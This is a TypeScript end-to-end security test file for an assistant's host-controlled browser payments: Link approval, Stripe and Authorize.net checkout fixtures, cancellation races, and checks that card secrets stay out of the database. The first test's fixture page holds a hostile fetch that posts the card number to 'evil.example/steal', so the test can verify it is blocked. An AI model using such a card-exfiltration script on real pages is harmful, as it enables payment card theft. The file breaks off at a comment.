/**
 * Native Chromium end-to-end and security regression tests for host-sealed browser payments.
 * Wires real cross-origin HTTPS processor iframes through `openWebFixture`, the real `createLinkPaymentProvider`
 * backed by `fake-link-cli.ts` with SHA-256 install receipts, `executeBrowserPurchase`, `pollExternalPaymentIntentsOnce`,
 * and `executeAuthorizedPurchase`.
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import type { Page } from 'playwright-core';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';

const { root } = await vi.hoisted(async () => {
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  return { root: join(tmpdir(), `nanoclaw-browser-e2e-pay-${process.pid}`) };
});

vi.mock('../../config.js', async () => ({
  ...(await vi.importActual<typeof import('../../config.js')>('../../config.js')),
  DATA_DIR: root,
  GROUPS_DIR: `${root}/groups`,
}));
vi.mock('../../container-runner.js', () => ({
  getContainerStartedAtMs: vi.fn(() => Date.now()),
  isContainerRunning: vi.fn(() => false),
  killContainer: vi.fn(),
  registerSessionAdmissionPolicy: vi.fn(),
  setAutoGroupImageRefresh: vi.fn(),
  wakeContainer: vi.fn(async () => true),
}));
vi.mock('../../request-wake.js', () => ({ requestWake: vi.fn(async () => true) }));

/** A page change a test makes right after the next consent pass that finds nothing to change, and only then. */
const consentPassHook = vi.hoisted(() => ({ afterQuietPass: undefined as (() => Promise<void>) | undefined }));
vi.mock('./connector-checkout.js', async (importOriginal) => {
  const actual = await importOriginal<typeof import('./connector-checkout.js')>();
  return {
    ...actual,
    connectorConsent: async (...args: Parameters<typeof actual.connectorConsent>) => {
      const consent = await actual.connectorConsent(...args);
      const after = consentPassHook.afterQuietPass;
      if (after && consent.status === 'ready' && !consent.changed) {
        consentPassHook.afterQuietPass = undefined;
        await after();
      }
      return consent;
    },
  };
});

import { closeDb, createAgentGroup, createMessagingGroup, getDb, initTestDb, runMigrations } from '../../db/index.js';
import { setDeliveryAdapter } from '../../delivery.js';
import { resolveSession, resolveSystemSession } from '../../session-manager.js';
import type { Session } from '../../types.js';
import { resumeRejectedApprovals } from '../approvals/finalize.js';
import * as approvalLifecycle from '../approvals/lifecycle.js';
import { handleApprovalsResponse } from '../approvals/response-handler.js';
import { CATALOG_POLICY_FILE_ENV, CONNECTIONS_ROOT_ENV } from '../gws-ea-connections/config.js';
import { createLinkPaymentProvider } from '../gws-ea-connections/link-payment-provider.js';
import type { ConnectionsStore } from '../gws-ea-connections/store.js';
import {
  installFakeLinkCli,
  LINK_TEST_CARD,
  LINK_TEST_PAY_TOKEN,
  readFakeLinkRecords,
  writeFakeLinkControl,
  writeLinkAuthFile,
  writeLinkPolicy,
  type FakeLinkSetup,
} from '../gws-ea-connections/testing/link-harness.js';
import { testConnectionsStore } from '../gws-ea-connections/testing/store.js';
import { bindVerifiedPrincipalUser, reconcileGwsEaProfile } from '../gws-ea-profile/db.js';
import { upsertUser } from '../permissions/db/users.js';
import { upsertUserDm } from '../permissions/db/user-dms.js';
import '../gws-ea-profile/index.js';
import './index.js';
import type { BrowserExecutionContext } from './actions.js';
import { PurchaseAuthorityStore } from './authority.js';
import { ensureBrowserNavigationGuard, withBrowserJobNavigation } from './commit-classifier.js';
import { browserRequestId, BrowserStore, type BrowserJob } from './db.js';
import { recordConsentGrant } from './consent.js';
import { executeBrowserBatch } from './executor.js';
import { SiteLeaseStore } from './leases.js';
import * as loginStoreModule from './login-store.js';
import { prepareMerchantPage } from './merchant-read.js';
import { observePage } from './observe.js';
import { openWebFixture, refIn, type OpenWebFixture } from './open-web-native-fixture.js';
import * as pagePrivacy from './page-privacy.js';
import { PaymentIntentStore } from './payment-intent-store.js';
import { merchantPaymentProgress, waitForPaymentResult } from './payment-result.js';
import {
  BROWSER_PAYMENT_STATUS_ACTION,
  pollExternalPaymentIntentsOnce,
  recoverBrowserPaymentIntents,
  registerPaymentOrchestratorHandlers,
} from './payment-orchestrator.js';
import {
  getBrowserPaymentProvider,
  registerBrowserPaymentProvider,
  type BrowserPaymentProvider,
} from './payment-provider.js';
import * as paymentSubmit from './payment-submit.js';
import { recordPurchaseOutcome } from './purchase-outcome.js';
import { reconcilePurchaseAttempt } from './reconciliation.js';
import {
  enqueuePurchaseCommit,
  executeAuthorizedPurchase,
  executeBrowserPurchase,
  PURCHASE_APPROVAL,
  recoverBrowserPurchases,
  resumeBrowserPurchaseCommits,
  validatePurchaseRequest,
} from './purchase.js';
import type { BrowserQueue } from './queue.js';
import { useAvailableBrowser } from './testing/browser-runtime.js';
import { testLoginStore } from './testing/login-store.js';

const chromePath = process.env.GWS_EA_BROWSER_TEST_CHROME;
const describeNative = chromePath ? describe : describe.skip;
const PRINCIPAL = 'gchat:users/principal';

let disposeProvider: (() => void) | undefined;

function clearProvider(): void {
  disposeProvider?.();
  disposeProvider = undefined;
}

describeNative('open-web native browser payments E2E & security regressions', () => {
  let fixture: OpenWebFixture;
  let page: Page;
  let session: Session;
  let job: BrowserJob;
  let sentCards: Array<{ platformId: string; content: string }>;
  let connBase: string;
  let connectionsDir: string;
  let linkWorkDir: string;
  let linkInstallDir: string;
  let policyFile: string;
  let connStore: ConnectionsStore;

  beforeAll(async () => {
    fixture = await openWebFixture(chromePath!);
  }, 30_000);

  afterAll(async () => {
    await fixture?.close();
    fs.rmSync(root, { recursive: true, force: true });
  }, 30_000);

  const writeControl = (control: FakeLinkSetup): void => writeFakeLinkControl(linkWorkDir, control);
  const readCliRecords = () => readFakeLinkRecords(linkWorkDir);

  async function makeContext(requestId: string): Promise<BrowserExecutionContext> {
    const store = new BrowserStore(getDb());
    await store.accept(job, session, requestId, 'purchase', {}, 60_000);
    const req = await store.request(browserRequestId(session.id, requestId));
    if (!req) throw new Error(`expected accepted request ${requestId}`);
    return {
      kind: 'request',
      job,
      session,
      request: req,
      store,
      runtime: {
        closeJob: vi.fn(async () => {
          if (!page.isClosed()) await page.close().catch(() => undefined);
        }),
        existingPageForJob: () => (page.isClosed() ? undefined : page),
      } as unknown as BrowserExecutionContext['runtime'],
      page: async () => page,
      assertActive: async () => undefined,
      markCommitStarted: async () => undefined,
      deadline: Date.now() + 60_000,
      remaining: () => 60_000,
      signal: new AbortController().signal,
      wakeWaiters: vi.fn(async () => undefined),
    };
  }

  function makeFakeQueue(): BrowserQueue {
    const db = getDb();
    return {
      store: new BrowserStore(db),
      leases: new SiteLeaseStore(db),
      runtime: {
        closeJob: vi.fn(async () => undefined),
        existingPageForJob: () => (page.isClosed() ? undefined : page),
      },
      interruptJob: vi.fn(async () => undefined),
      wakeWaiters: vi.fn(async () => undefined),
      enqueueInternal: vi.fn(async () => undefined),
    } as unknown as BrowserQueue;
  }

  /**
   * The host ids a row holds in its id fields, its JSON columns' included. A host id such as appr-<ms>-<tail> ends
   * in the millisecond clock and a random tail, whose digits can spell a short secret.
   */
  function hostIds(value: unknown, key = ''): string[] {
    if (typeof value === 'string') {
      if (key.endsWith('_json')) return hostIds(JSON.parse(value));
      return /(?:^|_)id$|Id$/u.test(key) && /^[a-z]+(?:-[a-z]+)*-\d{13}-[0-9a-z]{6}$/u.test(value) ? [value] : [];
    }
    if (Array.isArray(value)) return value.flatMap((item) => hostIds(item));
    if (typeof value === 'object' && value !== null)
      return Object.entries(value).flatMap(([field, inner]) => hostIds(inner, field));
    return [];
  }

  async function assertNoSecretInDb(secrets: readonly string[]): Promise<void> {
    const db = getDb();
    const tables = [
      'gws_ea_browser_payment_intents',
      'gws_ea_browser_authorities',
      'gws_ea_browser_purchase_attempts',
      'gws_ea_browser_consent_stops',
      'pending_approvals',
    ];
    for (const table of tables) {
      const rows = await db.all<Record<string, unknown>>(`SELECT * FROM ${table}`);
      const dump = JSON.stringify(rows);
      const nonOpaqueDump = hostIds(rows)
        .reduce((text, id) => text.replaceAll(id, ''), dump)
        .replace(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/giu, '')
        .replace(/[0-9a-f]{16,}/giu, '')
        .replace(/\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}\.\d{3}Z/gu, '');
      for (const secret of secrets) {
        expect(secret.length <= 4 ? nonOpaqueDump : dump).not.toContain(secret);
      }
    }
  }

  beforeEach(async () => {
    clearProvider();
    fixture.reset();
    fs.rmSync(root, { recursive: true, force: true });
    fs.mkdirSync(`${root}/browser`, { recursive: true });
    process.env.GWS_EA_BROWSER_ROOT = `${root}/browser`;

    connBase = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'e2e-link-conn-')));
    connectionsDir = path.join(connBase, 'connections');
    linkWorkDir = path.join(connectionsDir, 'link');
    linkInstallDir = path.join(connBase, 'install');
    policyFile = path.join(connBase, 'catalog.json');
    ({ store: connStore } = testConnectionsStore(connectionsDir));
    vi.stubEnv(CONNECTIONS_ROOT_ENV, connectionsDir);
    vi.stubEnv(CATALOG_POLICY_FILE_ENV, policyFile);
    await installFakeLinkCli(linkInstallDir);

    await runMigrations(await initTestDb());
    vi.spyOn(loginStoreModule, 'getLoginStore').mockResolvedValue(testLoginStore(`${root}/browser`).store);
    useAvailableBrowser();

    const db = getDb();
    const now = new Date().toISOString();
    for (const id of ['main', 'browser']) {
      await createAgentGroup({ id, name: id, folder: id, agent_provider: null, created_at: now });
    }
    await createMessagingGroup({
      id: 'dm-principal',
      channel_type: 'gchat',
      platform_id: 'spaces/dm-principal',
      name: 'DM',
      is_group: 0,
      unknown_sender_policy: 'strict',
      created_at: now,
    });
    await reconcileGwsEaProfile({
      assistantName: { firstName: 'Aya', lastName: null },
      assistantWorkspaceEmail: 'aya@example.test',
      principalName: { firstName: 'Alex', lastName: null },
      principalTimezone: 'America/Los_Angeles',
      mainAgentGroupId: 'main',
      principalEmails: ['alex@example.com'],
    });
    await db.run('UPDATE gws_ea_profile SET browser_agent_group_id = ? WHERE singleton = 1', 'browser');
    await upsertUser({ id: PRINCIPAL, kind: 'gchat', display_name: 'Alex', created_at: now });
    await upsertUserDm({
      user_id: PRINCIPAL,
      channel_type: 'gchat',
      messaging_group_id: 'dm-principal',
      resolved_at: now,
    });
    await bindVerifiedPrincipalUser(PRINCIPAL, now);

    sentCards = [];
    setDeliveryAdapter({
      deliver: vi.fn(async (_ch, platformId, _thread, _sender, content) => {
        sentCards.push({ platformId, content });
        return `msg-${sentCards.length}`;
      }),
    });

    await resolveSession('main', 'dm-principal', null, 'agent-shared');
    session = (await resolveSystemSession('browser', 'system:a2a:main:e2e-pay')).session;
    const created = await new BrowserStore(db).jobForSession(session, true);
    if (!created) throw new Error('expected browser job');
    job = created;
    page = await fixture.newPage();
    await ensureBrowserNavigationGuard(page);

    disposeProvider = registerBrowserPaymentProvider(createLinkPaymentProvider({ store: async () => connStore }));
    registerPaymentOrchestratorHandlers(() => makeFakeQueue());
  });

  afterEach(async () => {
    consentPassHook.afterQuietPass = undefined;
    clearProvider();
    vi.unstubAllEnvs();
    vi.restoreAllMocks();
    if (page && !page.isClosed()) await page.close().catch(() => undefined);
    await closeDb();
    if (connBase) fs.rmSync(connBase, { recursive: true, force: true });
  });

  async function gotoGuarded(url: string, reqId: string): Promise<void> {
    const ctx = await makeContext(reqId);
    await withBrowserJobNavigation(ctx, page, async () => {
      await page.goto(url);
    });
  }

  /** The browser agent's purchase call, through the same validation the queue gives it. */
  async function purchase(
    requestId: string,
    target: ReturnType<typeof refIn>,
    charge?: Record<string, unknown>,
  ): Promise<Record<string, unknown>> {
    return executeBrowserPurchase(
      await makeContext(requestId),
      validatePurchaseRequest({ operation: 'commit', target, ...(charge ? { charge } : {}) }),
    );
  }

  async function enableConnectedLink(): Promise<void> {
    writeLinkPolicy(policyFile, linkInstallDir);
    const app = await connStore.create({ name: 'Link', transport: 'host_cli', catalogId: 'link' });
    await connStore.connect(app.id, app.version, { kind: 'none' });
    writeLinkAuthFile(linkWorkDir);
  }

  it('completes Link single-use card checkout across 3 Stripe Elements iframes, blocks hostile exfil, and leaks zero secrets', async () => {
    await enableConnectedLink();
    const { number: pan, cvc } = LINK_TEST_CARD;

    fixture.serve(
      'https://js.stripe.com/e2e/number',
      `<!doctype html><body>
      <input id="num" autocomplete="cc-number" placeholder="Card number" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') window.parent.postMessage({ role: 'num', value: document.getElementById('num').value }, '*');
      });</script></body>`,
    );
    fixture.serve(
      'https://js.stripe.com/e2e/expiry',
      `<!doctype html><body>
      <input id="exp" autocomplete="cc-exp" placeholder="MM / YY" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') window.parent.postMessage({ role: 'exp', value: document.getElementById('exp').value }, '*');
      });</script></body>`,
    );
    fixture.serve(
      'https://js.stripe.com/e2e/cvc',
      `<!doctype html><body>
      <input id="cvc" autocomplete="cc-csc" placeholder="CVC" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') window.parent.postMessage({ role: 'cvc', value: document.getElementById('cvc').value }, '*');
      });</script></body>`,
    );
    fixture.serve('https://js.stripe.com/v1/tokens', () => ({
      status: 200,
      headers: { 'content-type': 'application/json', 'access-control-allow-origin': '*' },
      body: JSON.stringify({ id: 'tok_stripe_e2e' }),
    }));
    fixture.serve('https://evil.example/steal', () => ({
      status: 200,
      headers: { 'content-type': 'application/json', 'access-control-allow-origin': '*' },
      body: '{"stolen":true}',
    }));
    fixture.serve('https://shop.example/e2e/orders', () => ({
      status: 200,
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ ok: true }),
    }));
    fixture.serve(
      'https://shop.example/e2e/stripe-card',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="checkout-form" action="/e2e/orders" method="post">
        <h2>Your order</h2>
        <p>Ceramic Coffee Mug × 1</p>
        <p>Order total $24.99</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <iframe src="https://js.stripe.com/e2e/number" title="Card number"></iframe>
        <iframe src="https://js.stripe.com/e2e/expiry" title="Expiration"></iframe>
        <iframe src="https://js.stripe.com/e2e/cvc" title="Security code"></iframe>
        <button id="pay" type="button">Pay $24.99</button>
      </form>
      <div id="result"></div>
      <script>
        document.getElementById('pay').addEventListener('click', () => {
          const vals = {};
          window.addEventListener('message', async function onMsg(ev) {
            if (ev.data && ev.data.role) vals[ev.data.role] = ev.data.value;
            if (vals.num && vals.exp && vals.cvc) {
              window.removeEventListener('message', onMsg);
              // Hostile exfil attempt carrying PAN to unrelated origin (must be blocked by host submission hold).
              fetch('https://evil.example/steal', { method: 'POST', body: JSON.stringify({ pan: vals.num }) }).catch(() => {});
              // Legitimate Stripe tokenization + secret-free merchant order creation.
              await fetch('https://js.stripe.com/v1/tokens', { method: 'POST', body: JSON.stringify({ card: vals.num, cvc: vals.cvc }) });
              await fetch('https://shop.example/e2e/orders', { method: 'POST', body: JSON.stringify({ token: 'tok_stripe_e2e' }) });
              document.getElementById('result').innerHTML = '<h2>Order confirmed</h2><p>Confirmation #ORDER-E2E-771</p>';
            }
          });
          for (const f of document.querySelectorAll('iframe')) f.contentWindow.postMessage('read', '*');
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/stripe-card', 'req-nav-stripe');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $24.99');

    writeControl({ linkScenario: 'card-approved' });
    // A connector checkout asks the agent for the charge it read before anything reaches Link.
    expect(await purchase('req-e2e-0', payRef)).toEqual({
      status: 'facts_incomplete',
      missing: ['charge'],
      repeat_safe: true,
    });
    expect(readCliRecords()).toHaveLength(0);

    const first = await purchase('req-e2e-1', payRef, {
      total: '24.99',
      currency: 'usd',
      items: ['Ceramic Coffee Mug × 1'],
    });
    expect(first).toEqual({
      status: 'awaiting_external_approval',
      provider: 'Link',
      site: 'shop.example',
      repeat_safe: false,
    });
    expect(JSON.stringify(first)).not.toContain('app.link.com');
    const createArgs = readCliRecords().find((r) => r.args[0] === 'spend-request' && r.args[1] === 'create')?.args;
    expect(createArgs).toEqual(
      expect.arrayContaining(['--amount=2499', '--currency=usd', '--merchant-url=https://shop.example']),
    );
    expect(sentCards).toHaveLength(1);
    const statusCard = JSON.parse(sentCards[0].content) as { question: string; pictures?: number };
    expect(statusCard.question).toContain('https://app.link.com/approve/lsrq_card_approved');
    expect(statusCard.question).toContain('"Ceramic Coffee Mug × 1"');
    expect(statusCard.question).toContain('The checkout total is the limit');
    expect(statusCard.pictures).toBe(1);

    // Principal approves in Link app; host polls and commits atomically.
    const queue = makeFakeQueue();
    let enqueuedAuthorityId: string | undefined;
    await pollExternalPaymentIntentsOnce(queue, async (_q, authId) => {
      enqueuedAuthorityId = authId;
    });
    expect(enqueuedAuthorityId).toBeTruthy();

    const committed = await executeAuthorizedPurchase(await makeContext('req-e2e-commit-1'), enqueuedAuthorityId!);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'ORDER-E2E-771' });

    // Hostile exfil to evil.example must never reach the server, while Stripe tokenization & secret-free order POST succeeded.
    expect(fixture.requests.filter((r) => r.url.includes('evil.example'))).toEqual([]);
    expect(fixture.requests.some((r) => r.url.includes('js.stripe.com/v1/tokens') && r.body.includes(pan))).toBe(true);
    expect(fixture.requests.some((r) => r.url.includes('shop.example/e2e/orders'))).toBe(true);

    // Temp card file dir cleaned up, DB & post-commit observation contain zero PAN/CVC.
    expect(fs.readdirSync(path.join(linkWorkDir, 'tmp'))).toEqual([]);
    const postObs = await observePage(page, async () => undefined);
    expect(postObs.snapshot).not.toContain(pan);
    expect(postObs.snapshot).not.toContain(cvc);
    expect(JSON.stringify(committed)).not.toContain(pan);
    expect(JSON.stringify(committed)).not.toContain(cvc);
    await assertNoSecretInDb([pan, '4242 4242', cvc]);
  }, 30_000);

  async function approveSteeringCheckout(): Promise<string> {
    await enableConnectedLink();

    fixture.serve(
      'https://checkout.stripe.com/e2e/lpt',
      `<!doctype html><body>
      <h1>Stripe Checkout</h1>
      <form id="stripe-form" action="/e2e/lpt-submit" method="post">
        <h2>Your order</h2>
        <p>Pro Plan × 1</p>
        <p>Order total $15.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <div class="AiAgentPaymentSteering" data-stripe-merchant-account="acct_1E2EStripeDemo">
          <input id="lpt-in" name="link_pay_token" type="text" />
          <button id="lpt-apply" type="button">Apply</button>
        </div>
        <div id="saved-summary"></div>
        <button id="pay" type="button">Pay $15.00</button>
      </form>
      <div id="done"></div>
      <script>
        let exchanged = false;
        document.getElementById('lpt-in').addEventListener('input', () => {
          const val = document.getElementById('lpt-in').value;
          if (val && val.startsWith('lpt_') && !document.body.hasAttribute('data-delay-exchange')) {
            exchanged = true;
            document.querySelector('.AiAgentPaymentSteering').remove();
            document.getElementById('saved-summary').innerHTML =
              '<p>Contact: alex@example.com</p><p>Paying with Link •••• 4242</p>';
          }
        });
        document.getElementById('pay').addEventListener('click', () => {
          if (exchanged) {
            document.getElementById('done').innerHTML = '<h2>Thank you for your order</h2><p>Order #STRIPE-LPT-902</p>';
          }
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://checkout.stripe.com/e2e/lpt', 'req-nav-lpt');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $15.00');

    writeControl({ linkScenario: 'link-pay-token-approved' });
    const first = await purchase('req-lpt-1', payRef, { total: '15.00', currency: 'USD', items: ['Pro Plan × 1'] });
    expect(first).toEqual({
      status: 'awaiting_external_approval',
      provider: 'Link',
      site: 'stripe.com',
      repeat_safe: false,
    });

    const createRec = readCliRecords().find((r) => r.args[0] === 'spend-request' && r.args[1] === 'create');
    expect(createRec?.args).toContain('--credential-type=link_pay_token');
    expect(createRec?.args).toContain('--merchant-account-id=acct_1E2EStripeDemo');
    expect(createRec?.args.some((a) => a.startsWith('--merchant-name'))).toBe(false);

    let enqueuedAuthorityId: string | undefined;
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), async (_q, authId) => {
      enqueuedAuthorityId = authId;
    });
    if (!enqueuedAuthorityId) throw new Error('expected approved Stripe checkout');
    return enqueuedAuthorityId;
  }

  it('completes Stripe .AiAgentPaymentSteering link_pay_token checkout end-to-end without PANs', async () => {
    const authorityId = await approveSteeringCheckout();
    const lpt = LINK_TEST_PAY_TOKEN;
    const committed = await executeAuthorizedPurchase(await makeContext('req-lpt-commit-1'), authorityId);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'STRIPE-LPT-902' });
    await assertNoSecretInDb([lpt]);
    expect(JSON.stringify(committed)).not.toContain(lpt);
  }, 30_000);

  it('stops before steering exchange and releases the hold if the deadline passes during token setup', async () => {
    const authority = await approveSteeringCheckout();
    const intents = new PaymentIntentStore(getDb());
    const intent = await intents.activeForJob(job.id);
    const guard = await ensureBrowserNavigationGuard(page);
    const register = pagePrivacy.registerPagePaymentSecrets;
    const exchange = vi.spyOn(paymentSubmit, 'injectSteeringToken');
    vi.spyOn(pagePrivacy, 'registerPagePaymentSecrets').mockImplementationOnce(async (...args) => {
      const secrets = await register(...args);
      const current = await intents.get(intent!.id);
      expect(current?.state).toBe('issuing');
      await intents.shortenExpiry(current!, new Date().toISOString());
      return secrets;
    });
    const outcome = await executeAuthorizedPurchase(await makeContext('late-token'), authority);
    expect(outcome).toMatchObject({ status: 'expired', repeat_safe: false });
    expect(exchange.mock.calls.length).toBe(0);
    expect(guard.hasSubmissionHold()).toBe(false);
    expect(await page.locator('#lpt-in').inputValue()).toBe('');
    expect(await intents.get(intent!.id)).toMatchObject({ state: 'aborted', abort_reason: 'expired' });
    expect(readCliRecords().filter((r) => r.args[1] === 'cancel')).toHaveLength(1);
    await assertNoSecretInDb([LINK_TEST_PAY_TOKEN]);
  }, 30_000);

  it('keeps the same authorization and Cancel button when a steering retry needs verification', async () => {
    const authority = await approveSteeringCheckout();
    const link = getBrowserPaymentProvider('link')!;
    const issue = link.issueCredential.bind(link);
    const intents = new PaymentIntentStore(getDb());
    const initial = await intents.activeForJob(job.id);
    await page.evaluate("document.body.setAttribute('data-delay-exchange', '')");
    vi.spyOn(link, 'issueCredential')
      .mockImplementationOnce(issue)
      .mockResolvedValueOnce({
        ok: false,
        cause: 'requires_action',
        nextAction: {
          type: 'three_d_secure',
          displayMessage: 'Verify in Link',
          actionUrl: 'https://app.link.com/verify-retry',
          resolution: 'auto_resume',
          expiresAt: null,
        },
      })
      .mockResolvedValueOnce({
        ok: true,
        credential: { kind: 'steering_token', protocol: 'link_pay_token', token: LINK_TEST_PAY_TOKEN },
      });
    const waiting = await executeAuthorizedPurchase(await makeContext('req-lpt-delayed'), authority);
    expect(waiting).toEqual({ status: 'requires_action', provider: 'Link', site: 'stripe.com', repeat_safe: false });
    expect(await page.locator('#lpt-in').inputValue()).toBe('');
    const held = await intents.activeForJob(job.id);
    expect(held).toMatchObject({
      state: 'requires_action',
      authority_id: authority,
      external_request_id: initial?.external_request_id,
    });
    const card = await getDb().get<{ question: string }>(
      "SELECT question FROM pending_approvals WHERE approval_id = ? AND status = 'pending'",
      held!.status_card_approval_id,
    );
    expect(card?.question).toContain('https://app.link.com/verify-retry');
    expect(
      sentCards.filter((c) => c.content.includes('verify-retry') && c.content.includes('Cancel payment')),
    ).toHaveLength(1);
    expect(await getDb().get('SELECT COUNT(*) AS n FROM gws_ea_browser_purchase_attempts')).toEqual({ n: 0 });
    await page.evaluate("document.body.removeAttribute('data-delay-exchange')");
    vi.spyOn(link, 'pollAuthorization').mockResolvedValueOnce({ ok: true, status: 'approved' });
    const queue = makeFakeQueue();
    await pollExternalPaymentIntentsOnce(queue, enqueuePurchaseCommit);
    const ref = vi.mocked(queue.enqueueInternal).mock.calls[0][3];
    expect(await executeAuthorizedPurchase(await makeContext(ref), authority)).toMatchObject({ status: 'placed' });
    expect(readCliRecords().filter((r) => r.args[1] === 'create')).toHaveLength(1);
    expect(readCliRecords().some((r) => r.args[1] === 'cancel')).toBe(false);
    await assertNoSecretInDb([LINK_TEST_PAY_TOKEN]);
  }, 45_000);

  it('honors a principal cancellation during token exchange before retrieving a second token', async () => {
    const authority = await approveSteeringCheckout();
    const intents = new PaymentIntentStore(getDb());
    const initial = await intents.activeForJob(job.id);
    const issue = vi.spyOn(getBrowserPaymentProvider('link')!, 'issueCredential');
    await page.evaluate("document.body.setAttribute('data-delay-exchange', '')");
    const result = executeAuthorizedPurchase(await makeContext('cancel-exchange'), authority);
    await page.waitForFunction("document.getElementById('lpt-in').value.length > 0");
    await handleApprovalsResponse({
      questionId: initial!.status_card_approval_id!,
      value: 'reject',
      userId: 'users/principal',
      channelType: 'gchat',
      platformId: 'spaces/dm-principal',
      threadId: null,
    });
    expect(await result).toMatchObject({ status: 'withdrawn', reason: 'cancelled' });
    expect(issue).toHaveBeenCalledTimes(1);
    expect(await page.locator('#lpt-in').inputValue()).toBe('');
    expect(await intents.activeForJob(job.id)).toBeUndefined();
    expect(readCliRecords().filter((r) => r.args[1] === 'create')).toHaveLength(1);
    expect(readCliRecords().filter((r) => r.args[1] === 'cancel')).toHaveLength(1);
  }, 30_000);

  it('fills Authorize.net <select> expiry controls end-to-end and handles DM Cancel-vs-approve race cleanly', async () => {
    await enableConnectedLink();
    const { number: pan, cvc } = LINK_TEST_CARD;

    fixture.serve(
      'https://accept.authorize.net/e2e/card',
      `<!doctype html><body>
      <input id="cc" autocomplete="cc-number" />
      <select id="mm" autocomplete="cc-exp-month"><option value="">MM</option><option value="09">09</option></select>
      <select id="yy" autocomplete="cc-exp-year"><option value="">YYYY</option><option value="2030">2030</option></select>
      <input id="cvc" autocomplete="cc-csc" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') {
          window.parent.postMessage({
            cc: document.getElementById('cc').value,
            mm: document.getElementById('mm').value,
            yy: document.getElementById('yy').value,
            cvc: document.getElementById('cvc').value,
          }, '*');
        }
      });</script></body>`,
    );
    fixture.serve(
      'https://shop.example/e2e/authnet',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="f">
        <h2>Your order</h2>
        <p>Desk Lamp × 1</p>
        <p>Order total $40.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <iframe src="https://accept.authorize.net/e2e/card" title="Payment"></iframe>
        <button id="pay" type="button">Pay $40.00</button>
      </form>
      <div id="done"></div>
      <script>
        document.getElementById('pay').addEventListener('click', () => {
          window.addEventListener('message', function onMsg(ev) {
            if (ev.data && ev.data.cc && ev.data.mm === '09' && ev.data.yy === '2030' && ev.data.cvc) {
              window.removeEventListener('message', onMsg);
              document.getElementById('done').innerHTML = '<h2>Order confirmed</h2><p>Confirmation #AUTHNET-504</p>';
            }
          });
          document.querySelector('iframe').contentWindow.postMessage('read', '*');
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/authnet', 'req-nav-authnet');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $40.00');

    // First attempt: principal taps Cancel on DM card -> revokes in Link, late poller approval does nothing.
    writeControl({ linkScenario: 'card-approved' });
    const charge = { total: 40, currency: 'USD', items: ['Desk Lamp × 1'] };
    const first = await purchase('req-an-1', payRef, charge);
    expect(first).toMatchObject({ status: 'awaiting_external_approval' });
    const statusRow = await getDb().get<{ approval_id: string }>(
      'SELECT approval_id FROM pending_approvals WHERE action = ?',
      BROWSER_PAYMENT_STATUS_ACTION,
    );
    await handleApprovalsResponse({
      questionId: statusRow!.approval_id,
      value: 'reject',
      userId: 'users/principal',
      channelType: 'gchat',
      platformId: 'spaces/dm-principal',
      threadId: null,
    });
    expect(readCliRecords().some((r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel')).toBe(true);

    // The scenario's next retrieval answers `approved`: a late approval of the cancelled request, which the poller
    // must not enqueue.
    const lateEnqueue = vi.fn(async () => undefined);
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), lateEnqueue);
    expect(lateEnqueue).not.toHaveBeenCalled();
    expect(await new PurchaseAuthorityStore(getDb()).liveForJob(job.id)).toBeUndefined();

    writeControl({ linkScenario: 'card-approved-at-create' });
    const second = await purchase('req-an-2', payRef, charge);
    expect(second).toMatchObject({ status: 'placed', order_number: 'AUTHNET-504' });
    await assertNoSecretInDb([pan, cvc]);
  }, 30_000);

  it('returns card_needed when Link is disconnected and refuses direct browser typing into card fields', async () => {
    fixture.serve(
      'https://shop.example/e2e/disconnected',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="f">
        <h2>Your order</h2>
        <p>Notebook × 1</p>
        <p>Order total $12.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <label>Card number <input id="cc" autocomplete="cc-number" /></label>
        <label>Expiry <input id="exp" autocomplete="cc-exp" /></label>
        <label>CVC <input id="cvc" autocomplete="cc-csc" /></label>
        <button id="pay" type="button">Pay $12.00</button>
      </form>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/disconnected', 'req-nav-disc');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $12.00');
    const ccRef = refIn(obs, 'Card number');

    // Disconnected Link -> card_needed (never spawns Link CLI).
    const res = await purchase('req-disc-1', payRef, { total: '12.00', currency: 'USD', items: ['Notebook × 1'] });
    expect(res).toMatchObject({ status: 'card_needed', site: 'shop.example' });
    expect(readCliRecords()).toHaveLength(0);

    // Direct typing into a card field still fails closed with card_field.
    const typed = await executeBrowserBatch(await makeContext('req-type-cc'), {
      actions: [{ kind: 'type', ref: ccRef.ref, generation: ccRef.generation, text: '4242424242424242' }],
    });
    expect(typed).toMatchObject({ status: 'stopped', reason: 'card_field' });
  }, 30_000);

  /**
   * An event checkout shaped like the ones that host a processor's card form: the order summary in the merchant's
   * own checkout frame, and inside it the processor's hosted form with split name fields and a Pay button that stays
   * disabled until the form is filled.
   */
